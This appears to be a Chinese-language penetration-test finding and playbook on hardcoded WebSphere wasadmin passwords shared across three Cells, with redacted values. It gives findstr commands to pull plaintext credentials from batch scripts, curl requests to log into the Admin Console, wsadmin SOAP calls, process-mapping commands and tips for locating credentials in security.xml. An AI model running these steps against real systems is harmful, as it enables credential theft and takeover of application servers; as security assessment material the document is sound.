# WebSphere 三套 Cell 共用硬编码 wasadmin → 管理平面接管

> 口令、主机名、Cell 名、业务应用名均已脱敏。

## 0. 适用面与原理

WebSphere standalone Cell 的启动/停机脚本（本环境为 `E:\Scripts\*.bat`）常把 `stopServer.bat` 的主管理员口令以 **明文** 写在命令行参数里：

```bat
call E:\Profiles\<CELL_A>\bin\stopServer.bat server1 -username wasadmin -password <REDACTED>
```

同一批运维脚本对多个 Cell 各写一遍，导致 **多个独立 Cell 共用同一 wasadmin 口令**。
一旦拿到落地主机的命令执行（低权服务账号即可，脚本通常可读），即可：

1. 登录各 Cell 的 Admin Console（`/ibm/console`）
2. 用 `wsadmin` SOAP 调用 `AdminApp` / `AdminConfig` / `AdminControl`
   → 部署 WAR/JSP、改数据源/JVM/安全配置、停机 = 等价代码执行 + 管理面接管

## 1. 前置

- 已在 WebSphere 落地主机上取得命令执行（域服务账号即可）
- 该账号可读脚本目录与 `Profiles` 目录
- 9043-9045（HTTPS Console）与 8880-8882（SOAP）通常只监听 127.0.0.1，需在落地机上执行

## 2. 从脚本捞明文口令

```bat
findstr /i wasadmin E:\Scripts\*.bat
findstr /i "password" E:\Scripts\*.bat
```

回显示例（三个 Cell 各一行，口令相同）：

```text
E:\Scripts\<script>.bat:call E:\Profiles\<CELL_A>\bin\stopServer.bat server1 -username wasadmin -password <REDACTED>
E:\Scripts\<script>.bat:call E:\Profiles\<CELL_B>\bin\stopServer.bat server1 -username wasadmin -password <REDACTED>
E:\Scripts\<script>.bat:call E:\Profiles\<CELL_C>\bin\stopServer.bat server1 -username wasadmin -password <REDACTED>
```

## 3. Admin Console 正控

```bash
# 1) 建立会话
curl -k -c cj.txt -s -o /dev/null 'https://127.0.0.1:9043/ibm/console/'

# 2) 提交登录表单
curl -k -b cj.txt -c cj.txt -s -o /dev/null -D - \
  -X POST 'https://127.0.0.1:9043/ibm/console/j_security_check' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'j_username=wasadmin&j_password=<REDACTED>'
```

命中判据：

```http
HTTP 302
Location: https://127.0.0.1:9043/ibm/console/
```

再带 Cookie GET 首页，200 且正文命中 `ISC` / `Console` 标记（实测 1848B）。

对 9044、9045 重复同一请求（同一 body）：**均 302 → /ibm/console/**，证明三套 Cell 同口令。

## 4. 阴性对照（必做）

```bash
--data 'j_username=wasadmin&j_password=DefinitelyWrongPw9x'
# → HTTP 302 Location: https://127.0.0.1:9044/ibm/console/logonError.jsp
```

正控跳 `/ibm/console/`、负控跳 `/ibm/console/logonError.jsp` —— 两者可分，排除「任何口令都放行」的通配假象。

## 5. wsadmin SOAP 只读接管

```bat
:: PRD Cell
call E:\Profiles\<CELL_PRD>\bin\wsadmin.bat -user wasadmin -password <REDACTED> ^
     -conntype SOAP -port 8880 -lang jython -c "print(AdminControl.getNode())"

:: TRN Cell
call E:\Profiles\<CELL_TRN>\bin\wsadmin.bat -user wasadmin -password <REDACTED> ^
     -conntype SOAP -port 8881 -lang jython -c "print(AdminApp.list())"
```

实测回显：

```text
PRD → <CELL_PRD>
TRN → <DEPLOYED_APP_1>
      <DEPLOYED_APP_2>
```

## 6. 权限边界（为什么定 critical）

拿到 wasadmin 后可执行（无需再提权）：

- `AdminApp.install/update` → 向任意 Cell 部署 WAR/JSP
- `AdminConfig.modify` → 改数据源、JVM 参数、安全配置
- `AdminControl.invoke(..., "stop")` → 停机

即三台主机的代码执行 + 管理平面完全控制。
**只读验证（getNode / list）即可证明权限**；未经授权不要部署应用或停机。

## 7. 端口/进程定位（若不清楚哪套 Cell 对应哪个端口）

```bat
wmic process get ProcessId,CommandLine | findstr /i "ws_server\|nodeagent\|eComex"
```

实测三套独立 standalone Cell（无 DMGR），进程与端口一一对应：
`<PID_A>`=<CELL_A>(9043/8880)、`<PID_B>`=<CELL_B>(9044/8881)、`<PID_C>`=<CELL_C>(9045/8882)。

## 8. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 302 → logonError.jsp | 口令错或已轮换 | 回到脚本再取；检查是否有多个 wasadmin |
| 连接拒绝 | Console 只监听 127.0.0.1 | 在落地机上执行，或做本地端口转发 |
| wsadmin 认证失败 | 端口不是 SOAP 端口 | 试 `-conntype RMI` 或确认 8880-8882 |
| 脚本里找不到明文 | 口令在 security.xml 加密存放 | 查 `config/cells/<cell>/security.xml`，或用 `wsadmin -c "AdminTask.extractConfigProperties"` |